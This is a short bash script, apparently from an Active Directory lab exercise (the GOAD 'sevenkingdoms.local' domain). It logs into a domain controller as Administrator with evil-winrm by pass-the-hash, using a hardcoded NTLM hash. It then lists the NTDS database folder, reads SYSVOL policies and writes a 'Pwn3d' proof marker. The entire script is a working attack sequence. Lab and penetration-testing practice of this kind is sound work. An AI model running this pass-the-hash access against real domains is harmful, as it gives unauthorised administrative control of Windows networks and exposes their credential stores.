#!/usr/bin/env bash
# Inside WINTERFELL: read protected paths that only a DA can touch.
# We list NTDS folder (the Active Directory database), read a Group Policy
# file from SYSVOL, and write a marker file to C:\Users\Public to prove RW.

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator \
  -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
Write-Host "[*] Listing C:\Windows\NTDS (the Active Directory database folder):"
Get-ChildItem C:\Windows\NTDS -Force | Format-Table Name, Length, LastWriteTime
Write-Host ""
Write-Host "[*] Reading from SYSVOL (Group Policy share):"
Get-ChildItem 'C:\Windows\SYSVOL\domain\Policies' | Select-Object -First 5 Name
Write-Host ""
Write-Host "[*] Writing proof marker to C:\Users\Public\GOAD_PWN.txt:"
"Pwn3d by north\Administrator (PtH from Kali, $(Get-Date))" | Out-File C:\Users\Public\GOAD_PWN.txt -Encoding utf8
Get-Content C:\Users\Public\GOAD_PWN.txt
Write-Host ""
Write-Host "[*] List the marker file we just wrote:"
Get-ChildItem C:\Users\Public\GOAD_PWN.txt | Format-Table Name, Length, LastWriteTime
exit
PS_EOF
